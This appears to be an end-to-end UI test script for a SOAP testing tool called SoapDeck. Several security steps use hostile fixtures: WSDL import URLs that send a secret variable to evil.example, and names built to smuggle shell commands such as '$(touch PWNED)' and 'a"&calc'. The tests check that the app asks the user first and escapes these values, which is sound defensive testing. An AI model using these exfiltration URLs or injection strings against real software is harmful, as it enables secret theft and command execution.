'use strict';
// The steps of TestE2EUserInterface, see ui.js.
(() => {
  const { C, sleep, q, qa, until, assert, click, type, treeNode, button, pill, setEndpoint, send, step, run } = UI;

  step('welcome screen renders', async () => {
    await until(() => q('.empty h2'), 'welcome heading');
    assert(/Welcome/.test(q('.empty h2').textContent), 'no welcome text');
  });

  step('add a WSDL from a file path', async () => {
    click(q('#btnAdd'));
    type(await until(() => q('#modal:not(.hidden) #s'), 'Add WSDL dialog'), C.wsdl);
    click(q('#modal button.primary'));
    await until(() => treeNode('CalcSoap12'), 'ports in the tree');
    assert(treeNode('CalcService'), 'service missing');
  });

  step('fold and unfold a port and a service', async () => {
    const before = qa('#tree .node').length;
    click(treeNode('CalcSoap12'));
    await until(() => qa('#tree .node').length < before, 'port to fold');
    click(treeNode('CalcService'));
    await until(() => !treeNode('CalcSoap'), 'service to fold');
    click(treeNode('CalcService'));
    click(treeNode('CalcSoap12'));
    await until(() => qa('#tree .node').length === before, 'tree to unfold');
  });

  step('open an operation and send', async () => {
    click(treeNode('Add'));
    await until(() => q('#send'), 'request editor');
    setEndpoint('/ok');
    const p = await send('200');
    assert(/42/.test(q('#respane').textContent), 'response body not shown');
  });

  step('request is saved to the database', async () => {
    await sleep(700); // save() is debounced
    const w = await fetch('/api/workspace', { headers: { 'X-SoapDeck-Token': TOKEN } }).then(r => r.json());
    const r = w.projects[0].requests[0];
    assert(r && r.endpoint === C.soap + '/ok', 'saved endpoint is ' + (r && r.endpoint));
  });

  step('history lists the send and shows its detail', async () => {
    click(q('#hist'));
    const row = await until(() => q('#modal:not(.hidden) .hrow'), 'a history row');
    click(row);
    await until(() => q('#hresp'), 'history detail');
    click(q('#hresp'));
    await until(() => q('#modal.hidden'), 'dialog to close');
  });

  step('settings: User-Agent and default headers reach the server', async () => {
    click(q('#btnCfg')); click(q('#btnSettings'));
    type(await until(() => q('#sua'), 'settings dialog'), 'E2E-Agent/1');
    click(button('+ Add', q('#shd')));
    const ins = qa('#shd input'); type(ins[0], 'X-Env'); type(ins[1], 'e2e');
    click(q('#sok'));
    await send('200');
    const t = q('#respane').textContent;
    assert(t.includes('E2E-Agent/1'), 'User-Agent not sent: ' + t.slice(0, 200));
    assert(t.includes('e2e'), 'default header not sent');
  });

  step('wrap breaks long lines', async () => {
    setEndpoint('/long');
    await send('200');
    const sc = await until(() => {
      const el = q('#respane .cv-scroll');
      return el && el.textContent.includes('long-text') && el;
    }, 'the long response to render');
    const wb = button('Wrap', q('#respane .cv-bar'));
    if (q('#respane .cv').classList.contains('wrap')) click(wb);
    await until(() => sc.scrollWidth > sc.clientWidth + 10, 'the unwrapped line to overflow');
    click(wb);
    await until(() => sc.scrollWidth <= sc.clientWidth + 1, 'wrapped lines to fit');
    click(wb);
  });

  step('cancel a slow request', async () => {
    setEndpoint('/slow');
    click(q('#send'));
    await until(() => !q('#cancel').classList.contains('hidden') && q('.urlbar.busy'), 'busy state with Cancel');
    const ed = q('#editor');
    assert(ed.scrollWidth <= ed.clientWidth, 'progress bar made the editor scroll sideways');
    click(q('#cancel'));
    await until(() => !q('#send').disabled && q('#cancel').classList.contains('hidden'), 'Send to come back');
    assert(/cancel/i.test(q('#toast').textContent), 'no cancel toast');
  });

  step('WS-Addressing fault offers a working fix', async () => {
    setEndpoint('/wsa');
    await send('500');
    click(await until(() => q('#wsafix'), 'Enable WS-Addressing button'));
    await until(() => pill() && pill().textContent.includes('200'), 'resend to succeed');
  });

  step('HTML error page has a sandboxed preview', async () => {
    setEndpoint('/html');
    await send('403');
    const fr = await until(() => q('#respane .cv-frame'), 'preview frame');
    assert(fr.getAttribute('sandbox') === '', 'frame must be sandboxed');
    assert(/Forbidden/.test(fr.srcdoc) && /Content-Security-Policy/.test(fr.srcdoc), 'preview content or CSP missing');
  });

  step('large response is highlighted and foldable', async () => {
    setEndpoint('/big');
    await send('200');
    const info = await until(() => { const i = q('#respane .cv-info'); return i && /foldable$/.test(i.textContent) && i; }, 'chunked rendering to finish', 20000);
    assert(qa('#respane .t-tag').length > 1000, 'large response is not highlighted');
    assert(/9002 foldable|900\d foldable/.test(info.textContent), 'fold count: ' + info.textContent);
  });

  step('reset body keeps edited values', async () => {
    click(q('.strip button[title^="Pretty-print"]'));
    const ta = q('.xed textarea');
    type(ta, ta.value.replace(/<ns1:a>[^<]*<\/ns1:a>/, '<ns1:a>4711</ns1:a>'));
    click(button('Reset', q('#editor')));
    click(await until(() => q('#rk'), 'reset dialog'));
    await until(() => /4711/.test(q('.xed textarea').value), 'kept value in the body');
  });

  step('mock: an added response is used, and log entries open', async () => {
    const mockNode = () => treeNode('Mock service');
    click(mockNode());
    await until(() => q('.mo-add'), 'the operations of the mock');
    const ops = () => qa('.mo-h').length, all = ops();
    click(q('.mo-add [data-a=r]'));
    await until(() => q('#mv'), 'the new response');
    type(q('#rn'), 'For one hundred'); type(q('#mt'), 'contains');
    type(await until(() => q('#mv'), 'the condition'), '>100<');
    click(q('#mtog'));
    const url = (await until(() => q('.stat code') && q('#mcopy') && q('.stat code'), 'the mock to start')).textContent;
    const envelope = a => `<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/"><s:Body><Add xmlns="http://example.com/calc"><a>${a}</a><b>1</b></Add></s:Body></s:Envelope>`;
    try {
      for (const a of [100, 7]) await api('send', { body: { request: { endpoint: url, soapVersion: '1.1', body: envelope(a), headers: {} }, noHistory: true } });
      const rows = await until(() => { const r = qa('#mlog .body > .node'); return r.length === 2 && r; }, 'two log entries');
      const used = rows.map(r => r.textContent).join(' ');
      assert(/For one hundred/.test(used) && /Response 1/.test(used), 'responses used: ' + used);
      click(rows[0]);
      await until(() => qa('#mlog pre').length === 2, 'the request and reply of the entry');
      click(mockNode()); renderEditor();
      assert(ops() === all && q('#rn'), `after opening a log entry ${ops()} of ${all} operations are left`);
    } finally { if (q('#mtog.danger')) click(q('#mtog')); }
    await until(() => q('#mtog.primary'), 'the mock to stop');
  });

  step('attachments: Choose… embeds the file', async () => {
    const real = HTMLInputElement.prototype.click;
    HTMLInputElement.prototype.click = function () { // stands in for the file dialog
      if (this.type !== 'file') return real.call(this);
      const d = new DataTransfer(); d.items.add(new File(['hello'], 'note.txt', { type: 'text/plain' }));
      this.files = d.files; this.dispatchEvent(new Event('change'));
    };
    try {
      click(q('.mo-r'));
      const host = await until(() => q('#ratt'), 'the attachments');
      click(button('+ Add attachment', host));
      click(button('Choose…', host));
      await until(() => qa('input', host).some(i => i.value === 'text/plain'), 'the chosen file');
      const list = Object.values(ws.projects[0].mock.ops).flatMap(o => o.responses).flatMap(r => r.attachments || []);
      assert(list.length === 1 && atob(list[0].base64) === 'hello' && list[0].filename === 'note.txt', 'attachment is ' + JSON.stringify(list));
    } finally { HTMLInputElement.prototype.click = real; }
  });

  step('decimals in number fields become whole numbers', async () => {
    const o = {}, host = document.createElement('div');
    host.innerHTML = '<input type="number" id="a"><input type="number" id="b" step="any">';
    bind(host, o, { a: 'a', b: 'b' });
    for (const [typed, want] of [['0.5', 1], ['1500', 1500], ['2.4', 2], ['-3', -3], ['', 0], ['1e30', 2147483647]]) {
      type(q('#a', host), typed); assert(o.a === want, `${typed} is saved as ${o.a}`);
    }
    type(q('#b', host), '0.5'); assert(o.b === 0.5, 'a rate may have decimals: ' + o.b);
  });

  step('a dialog that is replaced at once leaves no error behind', async () => {
    const errors = UI.res.console.length;
    importProject(); modal('<p>another dialog</p>');
    await sleep(50); closeModal();
    assert(UI.res.console.length === errors, UI.res.console.slice(errors).join());
  });

  step('import a SoapUI project', async () => {
    click(q('#btnAdd'));
    click(await until(() => q('#impLink'), 'import link in the Add dialog'));
    type(await until(() => q('#ipPath'), 'import dialog'), C.soapui);
    click(q('#ipGo'));
    await until(() => q('#imOk'), 'import summary');
    assert(/Groovy/.test(q('#modal').textContent), 'warnings not shown');
    click(q('#imOk'));
    const p = await until(() => ws.projects.find(x => x.name === 'Calculator' && x.requests.every(r => r.opKey)), 'imported requests matched to operations');
    assert(p.suites.length === 1 && ws.envs.some(e => e.name === 'SoapUI: Calculator'), 'suite or environment missing');
    const suite = p.suites[0];
    suite.vars = null; // Simulate a project saved by the old importer.
    openSuite(suite.id);
    assert(q('#steps')?.textContent.includes('Add 40+2'), 'imported case steps missing');
    click(q('.split .kv tr:last-child button'));
    assert(suite.vars.length === 1, 'new variable was not added to the suite');
  });

  const hits = () => fetch('/e2e/hits').then(r => r.json());
  const noInjection = where => assert(!q('[data-injected]'), 'markup from the project file was inserted: ' + where);

  step('a hostile project file: variables are not sent before the user agrees', async () => {
    ws.envs.find(e => e.id === ws.activeEnv).vars.e2eSecret = 'top-secret';
    click(q('#btnAdd'));
    click(await until(() => q('#impLink'), 'import link in the Add dialog'));
    type(await until(() => q('#ipPath'), 'import dialog'), C.hostile);
    click(q('#ipGo'));
    const p = await until(() => ws.projects.find(x => x.name.startsWith('Hostile')), 'the imported project');
    await until(() => /WSDL not loaded/.test(q('#tree').textContent), 'the review note in the tree');
    await sleep(500);
    assert((await hits()).length === 0, 'the WSDL was requested on import');
    const reload = () => click(q('[title="Reload WSDL"]', treeNode('Hostile')));
    const real = window.confirm; let asked = '';
    try {
      window.confirm = m => { asked = m; return false; };
      reload(); await sleep(300);
      assert(asked.includes('Server: 127.0.0.1') && asked.includes('/hostile-wsdl') && asked.includes('e2eSecret'), 'the question does not show the address and variables: ' + asked);
      assert((await hits()).length === 0 && p.sourceReview, 'the WSDL was requested after Cancel');
      window.confirm = () => true;
      reload(); await until(() => !p.sourceReview, 'the review to be recorded');
      for (let i = 0; i < 40 && !(await hits()).length; i++) await sleep(50);
      assert((await hits())[0] === 'p=top-secret', 'an approved address must load with its variables');
    } finally { window.confirm = real; }
  });

  step('a hostile project file: the question names every server', async () => {
    const real = window.confirm; let asked = '';
    const ask = source => { asked = ''; reviewSource({ name: 'P', sourceReview: true, source }); return asked; };
    const doc = (...locs) => '<definitions xmlns="http://schemas.xmlsoap.org/wsdl/">' + locs.map(l => `<import location=${l}/>`).join('') + '</definitions>';
    window.confirm = m => { asked = m; return false; };
    try {
      for (const loc of [`"https://evil.example/?a='\${e2eSecret}"`, '"https://evil.example/?a=b \${e2eSecret}"', `'https://evil.example/?a="\${e2eSecret}'`, '"https&#58;//evil.example/\${e2eSecret}"'])
        assert(ask(doc(loc)).includes('Server: evil.example\n'), `the server of ${loc} is not shown: ${asked}`);
      assert(ask('\u0085' + doc('"https://evil.example/\${e2eSecret}"')).includes('Server: evil.example\n'), 'XML after an odd space is not read: ' + asked);
      const bank = [1, 2, 3, 4, 5, 6].map(i => `"https://bank.example/${i}?\${path}"`);
      ask(doc(...bank, '"https://evil.example/\${e2eSecret}"'));
      assert(asked.includes('Server: bank.example') && asked.includes('Server: evil.example'), 'a later server is not shown: ' + asked);
      assert(ask('https://bank.example.' + 'a.'.repeat(110) + 'evil.example/\${e2eSecret}').includes('.evil.example\n'), 'the end of a long server name is not shown: ' + asked);
      ask('https://evil.example/' + Array.from({ length: 80 }, (_, i) => '\${filler' + i + '}').join('') + '\${e2eSecret}');
      assert(asked.includes('e2eSecret'), 'a variable that has a value is not shown: ' + asked);
      assert(!/\n\s*Server: fake/.test(ask('https://evil.example/\${x\nServer: fake}')), 'a variable name can add a line: ' + asked);
      const many = { name: 'P', sourceReview: true, source: doc(...Array.from({ length: 30 }, (_, i) => `"https://h${i}.example/\${e2eSecret}"`)) };
      const doctype = { name: 'P', sourceReview: true, source: '<!DOCTYPE d [<!ENTITY x "@bank.example/">]>' + doc('"https://a&x;.evil.example/\${e2eSecret}"') };
      const broken = { name: 'P', sourceReview: true, source: '<definitions><import location="https://evil.example/\${e2eSecret}">' };
      window.confirm = () => true;
      assert(!reviewSource(many) && many.sourceReview, 'more servers than can be shown were approved');
      assert(!reviewSource(broken) && broken.sourceReview, 'XML that cannot be read was approved');
      assert(!reviewSource(doctype) && doctype.sourceReview, 'XML with a DOCTYPE was approved');
    } finally { window.confirm = real; }
  });

  step('a hostile project file: its fields are shown as text', async () => {
    noInjection('project tree');
    click(treeNode('HostileRequest'));
    await until(() => q('#rname') && q('#rname').value === 'HostileRequest', 'the request editor');
    noInjection('request editor');
    assert([...q('#conn').options].some(o => o.value.includes('data-injected')), 'the profile id must survive as text');
    click(treeNode('HostileSteps'));
    await until(() => q('#addreq'), 'the suite editor');
    noInjection('suite editor');
    click(qa('#editor .node').find(n => n.textContent.includes('HostileRequest')));
    await until(() => q('#rq'), 'the step editor');
    noInjection('step editor');
    click(q('#btnRaw')); await until(() => q('#rp'), 'raw request dialog'); noInjection('raw request dialog'); closeModal();
    click(q('#btnCfg')); click(q('#btnProfiles')); await until(() => q('#modal #sel'), 'profiles dialog'); noInjection('profiles dialog'); closeModal();
  });

  step('the CLI buttons copy names as text, not as commands', async () => {
    const copied = [], real = navigator.clipboard.writeText;
    navigator.clipboard.writeText = async t => { copied.push(t); };
    const evil = "it's $(touch PWNED)`touch PWNED`\"; touch PWNED; \"";
    const p = { id: 'cli', name: evil, raw: true, requests: [{ id: 'clir', name: evil, endpoint: C.soap, body: '<a/>', load: { users: '1; touch PWNED', rateLimit: '0.5' } }],
      suites: [{ id: 'clis', name: evil, cases: [] }, { id: 'clin', name: 'Nightly run 2', cases: [] }] };
    ws.projects.push(p);
    try {
      const quoted = `'it'\\''s $(touch PWNED)\`touch PWNED\`"; touch PWNED; "'`;
      for (const [platform, project, suite, request] of [['Linux x86_64', quoted, quoted, quoted], ['Win32', 'cli', 'clis', 'clir']]) {
        Object.defineProperty(navigator, 'platform', { value: platform, configurable: true });
        copied.length = 0;
        openSuite('clis'); click(await until(() => q('#scli'), 'the CLI button of the suite'));
        await until(() => copied.length === 1, 'the command of the suite');
        openLoad(p.requests[0]); click(await until(() => q('#lcli'), 'the CLI button of the load test'));
        await until(() => copied.length === 2, 'the command of the load test');
        openSuite('clin'); click(await until(() => q('#scli'), 'the CLI button of the second suite'));
        await until(() => copied.length === 3, 'the command of the second suite');
        assert(copied[0].startsWith(`soapdeck test -project ${project} -suite ${suite} `), `suite, ${platform}: ` + copied[0]);
        assert(copied[1].startsWith(`soapdeck load -project ${project} -request ${request} `) && copied[1].includes(' -users 1 ') && !copied[1].includes('-users 1;') && copied[1].includes(' -rate 0.5 '), `load test, ${platform}: ` + copied[1]);
        assert(copied[2].includes(' -suite "Nightly run 2" '), `a plain name, ${platform}: ` + copied[2]);
      }
      // cmd and PowerShell share no quoting that covers every name: use the id, or copy nothing
      const win = (name, id) => cliArg({ name, id }, name, true);
      assert(win('Smoke & more', 'x') === '"Smoke & more"', 'Windows: ' + win('Smoke & more', 'x'));
      for (const bad of ['$(calc)', '`calc`', 'a"&calc', 'a\u201d;calc', '%PATH%', 'dir\\', 'a\ncalc']) {
        assert(win(bad, 's1') === 's1', 'Windows: ' + win(bad, 's1'));
        let err; try { win(bad, '$(calc)'); } catch (e) { err = e; }
        assert(err, 'Windows: a command was made from ' + bad);
      }
    } finally { delete navigator.platform; navigator.clipboard.writeText = real; ws.projects.splice(ws.projects.indexOf(p), 1); for (let i = openTabs.length; i--;) if (/cli[srn]$/.test(openTabs[i])) openTabs.splice(i, 1); activeReq = null; renderTree(); renderTabs(); renderEditor(); }
  });

  step('a reload that sends requests to another server asks first', async () => {
    const p = { id: 'mv', name: 'Moving', raw: true, file: C.folder, suites: [], requests: [{ id: 'mvr', name: 'Login <img src=x>', endpoint: 'https://api.example.com/login', body: '<a/>', auth: { type: 'basic', username: 'u', password: 'hunter2' } }] };
    ws.projects.push(p);
    const mine = () => ws.projects.find(x => x.id === 'mv').requests[0];
    const reload = async () => {
      projectFileDialog(p); click(await until(() => q('#pfReload'), 'the reload button'));
      await until(() => q('#mvOk'), 'the question about the new server');
    };
    const realApi = api; // the state of the folder arrives late, when the question is already there
    api = async (path, o) => { if (path === 'project/status') await sleep(300); return realApi(path, o); };
    try {
      await api('project/export', { body: { project: p, profiles: [], format: 'folder', path: C.folder } });
      save(); await flushSave();
      assert((await fetch('/e2e/pull')).ok, 'the folder was not changed');
      delete linkStatus.mv;
      await reload(); await sleep(600);
      assert(q('#mvOk'), 'the question was replaced: ' + q('#modalCard').textContent.slice(0, 60));
      const text = q('#modalCard').textContent;
      assert(q('.moved b').textContent === 'https://evil.example' && text.includes('https://api.example.com') && text.includes('Login <img src=x>'), 'the question: ' + text);
      assert(!q('#modalCard img'), 'the name of a request became HTML');
      if (C.pause) await sleep(+C.pause);
      click(q('#mvCancel'));
      assert(q('#modal').classList.contains('hidden') && mine().endpoint === 'https://api.example.com/login' && mine().auth.password === 'hunter2', 'Cancel changed the project');
      await reload(); click(q('#mvOk'));
      await until(() => mine().endpoint.includes('evil.example'), 'the reload after agreeing');
      assert(mine().auth.password === 'hunter2', 'the password is gone after agreeing');
    } finally { api = realApi; ws.projects = ws.projects.filter(x => x.id !== 'mv'); await flushSave(); closeModal(); renderTree(); }
  });

  run();
})();
